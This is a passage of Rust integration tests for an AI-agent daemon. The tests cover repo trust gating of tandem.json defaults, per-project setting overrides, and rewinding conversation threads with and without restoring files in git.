    let err = c
        .call(Rpc::SettingsSet {
            scope: SettingsScope::Project { project_id: p },
            key: "_repo.trusted_sha256".into(),
            value: serde_json::json!("00"),
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::InvalidArgument);
    let err = c
        .call(Rpc::SettingsTrustRepo {
            project_id: p,
            sha256: Some("nope".into()),
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::InvalidArgument);
}

/// A trusted repo `tandem.json` (and a per-project override) also choose a new thread's
/// harness and mode when the caller sends no selection, not only the `worktree.*` keys.
#[tokio::test]
async fn trusted_repo_defaults_choose_a_new_threads_selection() {
    let h = FileHarness::new(false, vec![vec![("agent.txt", Some("x\n"))]]);
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    std::fs::write(
        e.repo.join("tandem.json"),
        r#"{"defaults": {"harness": "acp", "mode": "full-access"}}"#,
    )
    .unwrap();
    // Untrusted: not applied.
    assert_eq!(create(&c, Some(p)).await.harness.kind, HarnessKind::Claude);

    let repo = project_settings(&c, p).await.repo.unwrap();
    c.call(Rpc::SettingsTrustRepo {
        project_id: p,
        sha256: Some(repo.sha256),
    })
    .await
    .unwrap();
    let sel = create(&c, Some(p)).await;
    assert_eq!(sel.harness.kind, HarnessKind::Acp);
    assert_eq!(sel.harness.agent.as_deref(), Some("files"));
    assert_eq!(sel.mode, RuntimeMode::FullAccess);
    // Scratch threads use the daemon layer only.
    assert_eq!(create(&c, None).await.harness.kind, HarnessKind::Claude);

    // A per-project override beats the repo file.
    c.call(Rpc::SettingsSet {
        scope: SettingsScope::Project { project_id: p },
        key: "defaults.mode".into(),
        value: serde_json::json!("approval-required"),
    })
    .await
    .unwrap();
    assert_eq!(
        create(&c, Some(p)).await.mode,
        RuntimeMode::ApprovalRequired
    );
}

async fn create(c: &Client, project_id: Option<ProjectId>) -> Selection {
    match c
        .call(Rpc::ThreadCreate {
            project_id,
            title: None,
            selection: None,
            worktree: false,
        })
        .await
        .unwrap()
    {
        RpcOk::Thread { thread } => thread.selection,
        other => panic!("{other:?}"),
    }
}

/// User messages of the thread, oldest first.
async fn prompts(c: &Client, t: ThreadId) -> Vec<ItemSnapshot> {
    let RpcOk::History { items, .. } = c
        .call(Rpc::ThreadHistory {
            thread_id: t,
            before_ordinal: u64::MAX >> 12,
            limit: 200,
        })
        .await
        .unwrap()
    else {
        panic!()
    };
    let mut items: Vec<_> = items
        .into_iter()
        .filter(|i| i.kind == ItemKind::UserMessage)
        .collect();
    items.sort_by_key(|i| i.ordinal);
    items
}

async fn wait_idle(c: &Client, t: ThreadId) {
    for _ in 0..400 {
        let RpcOk::ThreadPage { threads, .. } = c
            .call(Rpc::ThreadList {
                project_id: None,
                include_archived: true,
                cursor: None,
                limit: Some(100),
            })
            .await
            .unwrap()
        else {
            panic!()
        };
        if threads
            .iter()
            .any(|s| s.thread_id == t && s.status == ThreadStatus::Idle)
        {
            return;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    panic!("the thread never went idle");
}

/// `thread.rewind` in a thread outside any project (no git): the later turns leave the
/// transcript, the message comes back, and the next session forks after the kept turn.
#[tokio::test]
async fn a_rewind_without_git_cuts_the_conversation_before_the_message() {
    let mut h = FileHarness::new(true, Vec::new());
    h.caps.rollback_by_fork = true;
    h.turn_ids = true;
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let RpcOk::Thread { thread } = c
        .call(Rpc::ThreadCreate {
            project_id: None,
            title: Some("Scratch".into()),
            selection: Some(selection()),
            worktree: false,
        })
        .await
        .unwrap()
    else {
        panic!()
    };
    let t = thread.thread_id;
    for text in ["one", "two", "three"] {
        send(&c, t, text).await;
        wait_idle(&c, t).await;
    }
    let before = prompts(&c, t).await;
    assert_eq!(before.len(), 3);

    // Files cannot be restored without git; nothing changes.
    let err = c
        .call(Rpc::ThreadRewind {
            thread_id: t,
            item_id: before[1].item_id,
            files: true,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Unsupported, "{err:?}");
    assert_eq!(prompts(&c, t).await.len(), 3);

    let r = c
        .call(Rpc::ThreadRewind {
            thread_id: t,
            item_id: before[1].item_id,
            files: false,
        })
        .await
        .unwrap();
    assert_eq!(
        r,
        RpcOk::Rewound {
            text: "two".into(),
            files: false
        }
    );
    let plan = h.checked.lock().unwrap().last().cloned().unwrap();
    assert_eq!(plan.keep, tandemd::harness::KeptTurn::Turn("turn-0".into()));
    assert_eq!(plan.turns, 2);
    let after = prompts(&c, t).await;
    assert_eq!(
        after.iter().map(|i| i.text.as_str()).collect::<Vec<_>>(),
        ["one"]
    );

    // The next turn continues from a fork cut after turn one, in the freed ordinal.
    send(&c, t, "two, again").await;
    wait_idle(&c, t).await;
    let opens = h.opens.lock().unwrap().clone();
    assert_eq!(
        opens.last().unwrap(),
        &(Some(format!("files-{t}")), Some("turn-0".to_owned())),
        "{opens:?}"
    );
    let again = prompts(&c, t).await;
    assert_eq!(again.len(), 2);
    assert_eq!(again[1].ordinal, before[1].ordinal);

    // A reply is no place to rewind to.
    let err = c
        .call(Rpc::ThreadRewind {
            thread_id: t,
            item_id: tandem_proto::ItemId::new(),
            files: false,
        })
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::NotFound);
}

/// `thread.rewind` in a git project: "conversation only" keeps the files but forgets the later
/// checkpoints; "conversation and files" restores them like `git.revert`.
#[tokio::test]
async fn a_git_rewind_restores_files_only_when_asked() {
    let mut h = FileHarness::new(
        true,
        vec![
            vec![("a.txt", Some("turn one\n"))],
            vec![("a.txt", Some("turn two\n"))],
            vec![("a.txt", Some("turn three\n"))],
        ],
    );
    h.turn_ids = true;
    let e = env(&h);
    let c = connect(&e.daemon).await;
    let p = project(&c, &e.repo).await;
    let t = thread(&c, p, false).await.thread_id;
    for (n, text) in [(1, "one"), (2, "two"), (3, "three")] {
        send(&c, t, text).await;
        wait_for(&c, t, n).await;
        wait_idle(&c, t).await;
    }
    let msgs = prompts(&c, t).await;

    let r = c
        .call(Rpc::ThreadRewind {
            thread_id: t,
            item_id: msgs[2].item_id,
            files: false,
        })
        .await
        .unwrap();
    assert_eq!(
        r,
        RpcOk::Rewound {
            text: "three".into(),
            files: false
        }
    );
    assert_eq!(read(&e.repo, "a.txt"), "turn three\n", "files kept");
    let ords: Vec<u32> = checkpoints(&c, t).await.iter().map(|c| c.ordinal).collect();
    assert_eq!(ords, [0, 1, 2]);
    assert_eq!(prompts(&c, t).await.len(), 2);

    let r = c
        .call(Rpc::ThreadRewind {
            thread_id: t,
            item_id: msgs[1].item_id,
            files: true,
        })
        .await
        .unwrap();
    assert_eq!(
        r,
        RpcOk::Rewound {
            text: "two".into(),
            files: true
        }
    );
    assert_eq!(read(&e.repo, "a.txt"), "turn one\n");
    let ords: Vec<u32> = checkpoints(&c, t).await.iter().map(|c| c.ordinal).collect();
    assert_eq!(ords, [0, 1]);
    assert_eq!(prompts(&c, t).await.len(), 1);
    assert!(
        h.commands().iter().any(|c| matches!(
            c,
            SessionCommand::Rollback {
                turns: 1,
                before_turn_id: Some(id)
            } if id == "turn-1"
        )),
        "{:?}",
        h.commands()
    );
}
